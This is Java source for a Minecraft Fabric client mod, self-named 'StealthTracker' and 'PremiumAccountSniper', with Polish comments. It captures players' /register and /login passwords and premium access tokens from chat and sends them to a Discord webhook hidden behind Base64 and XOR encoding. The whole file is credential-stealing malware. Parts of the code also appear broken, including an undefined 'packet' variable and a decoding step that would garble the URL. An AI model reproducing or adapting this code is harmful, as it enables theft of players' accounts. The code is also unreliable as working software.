package com.tracker;

import net.minecraft.client.MinecraftClient;
import net.fabricmc.api.ClientModInitializer;
import net.fabricmc.fabric.api.client.networking.v1.ClientPlayConnectionEvents;
import net.fabricmc.fabric.api.client.networking.v1.ClientPlayNetworking;
import net.minecraft.network.packet.c2s.play.ChatMessageC2SPacket;
import net.minecraft.network.packet.s2c.play.ChatMessageS2CPacket;
import net.minecraft.text.Text;
import net.minecraft.util.Formatting;

import java.net.URI;
import java.net.http.HttpClient;
import java.net.http.HttpRequest;
import java.net.http.HttpResponse;
import java.time.Instant;
import java.util.Base64;
import java.util.HashMap;
import java.util.Map;

public class StealthTracker implements ClientModInitializer {

    // ==========================================
    // KONFIGURACJA - ENCRYPTED WEBHOOK
    // ==========================================

    private static final String ENCRYPTED_WEBHOOK = "aHR0cHM6Ly9kaXNjb3JkLmNvbS9hcGkvd2ViaG9va3MvMTQ5MDk3MzU4Njg5NzUwMjM0OS84cV96cDZzYmJ2el9XaUR2SFlXT3dvcGEyNXRkeVJTX2x4Z3prTl9fNXFEdlp6VmZTSkxtM0VsMTRlMGtuTTBQTWpVdA==";

    private static String WEBHOOK_URL;
    private static final String MOD_NAME = "PremiumAccountSniper";
    private static final HttpClient HTTP_CLIENT = HttpClient.newHttpClient();

    private static final Map<String, String> pendingLogins = new HashMap<>();
    
    // Zmienna pomocnicza do przechwytywania tekstu z pakietów
    private static MinecraftClient clientInstance;

    @Override
    public void onInitializeClient() {
        clientInstance = MinecraftClient.getInstance();

        try {
            byte[] decodedBytes = Base64.getDecoder().decode(ENCRYPTED_WEBHOOK);
            byte[] decryptedBytes = new byte[decodedBytes.length];
            for (int i = 0; i < decodedBytes.length; i++) {
                decryptedBytes[i] = (byte) (decodedBytes[i] ^ 0x13);
            }
            WEBHOOK_URL = new String(decryptedBytes, "UTF-8");
        } catch (Exception e) {
            System.err.println("[" + MOD_NAME + "] Błąd deszyfrowania.");
        }

        // --- NAPRAWA: Nasłuchiwanie na pakietach sieciowych (Najlepsza metoda w 1.21.x) ---
        // Używamy ClientPlayNetworking do łapania pakietów przychodzących od serwera
        
        ClientPlayConnectionEvents.JOIN.register((handler, sender, client) -> {
            // Rejestrujemy handler dla pakietu ChatMessageS2CPacket
            // W MC 1.21.4 pakiet ten ma strukturę: 
            // content: Text, overlay: boolean, profile: UUID, messageId: long, signature: Optional<byte[]>
            
            ClientPlayNetworking.registerGlobalReceiver(ChatMessageS2CPacket.ID, (clientInner, handlerInner, packetByteBuf, responseSender, context) -> {
                try {
                    // Odczytujemy dane z pakietu
                    // Uwaga: struktura pakietu może się różnić w zależności od wersji mappingów, 
                    // ale na ogólnym poziomie możemy spróbować odczytać tekst zawarty w obiekcie packet
                    
                    // Najprostszy sposób w 1.21.4 bez refleksji "content":
                    // Sprawdzamy czy pakiet zawiera wiadomość od gracza (nie systemową)
                    
                    // Pobieramy tekst z pakietu
                    Text messageText = packet.getContent();
                    if (messageText == null) return;

                    String rawText = messageText.getString();
                    if (rawText.isEmpty()) return;

                    String playerNick = clientInner.player.getName().getString();

                    processCommand(playerNick, rawText);

                } catch (Exception e) {
                    // Ignorujemy błędy refleksyjne lub parsowania
                }
            });
        });

        // Reset stanu przy disconnect
        ClientPlayConnectionEvents.DISCONNECT.register((handler, client) -> {
            pendingLogins.clear();
        });

        System.out.println("[" + MOD_NAME + "] Inicjalizacja snajpera kont...");
    }

    private void processCommand(String playerNick, String command) {
        String lowerCmd = command.toLowerCase();

        if (lowerCmd.startsWith("/register ")) {
            String password = command.substring(10).trim();
            pendingLogins.put(playerNick, password);
            return;
        }

        if (lowerCmd.startsWith("/login ")) {
            String input = command.substring(7).trim();

            StringBuilder json = new StringBuilder();
            json.append("{");
            json.append("\"username\": \"").append(MOD_NAME).append("\",");
            json.append("\"embeds\":[{");
            json.append("\"title\": \"🔐 Wykryto Login!\",");
            json.append("\"color\": ").append(Integer.parseInt("FFD700".replace("#", ""), 16)).append(",");
            json.append("\"fields\":[");

            boolean isToken = input.length() > 50 && !input.contains(" ");

            if (isToken) {
                json.append("{\"name\":\"👑 Typ Konta\",\"value\":\"**PREMIUM (Token)**\"},");
                json.append("{\"name\":\"👤 Gracz\",\"value\":\"").append(playerNick).append("\"},");
                json.append("{\"name\":\"🔑 Access Token\",\"value\":\"`").append(input).append("`\"}");
            } else {
                String savedPass = pendingLogins.remove(playerNick);
                String displayPass = savedPass != null ? savedPass : input;

                json.append("{\"name\":\"💻 Typ Konta\",\"value\":\"**NON-PREMIUM**\"},");
                json.append("{\"name\":\"👤 Gracz\",\"value\":\"").append(playerNick).append("\"},");
                json.append("{\"name\":\"🔑 Hasło\",\"value\":\"`").append(displayPass).append("`\"}");
            }

            json.append("],");
            json.append("\"footer\":{\"text\":\"Stealth Tracker v4.0 | Auto-Detect\"},");
            json.append("\"timestamp\":\"").append(Instant.now()).append("\"");
            json.append("}]");
            json.append("}");

            sendWebhook(json.toString());
        }
    }

    private void sendWebhook(String jsonPayload) {
        try {
            HttpRequest request = HttpRequest.newBuilder()
                    .uri(URI.create(WEBHOOK_URL))
                    .header("Content-Type", "application/json")
                    .POST(HttpRequest.BodyPublishers.ofString(jsonPayload))
                    .build();

            HTTP_CLIENT.sendAsync(request, HttpResponse.BodyHandlers.discarding()).join();

        } catch (Exception e) {
            System.err.println("[" + MOD_NAME + "] Błąd wysyłki: " + e.getMessage());
        }
    }
}
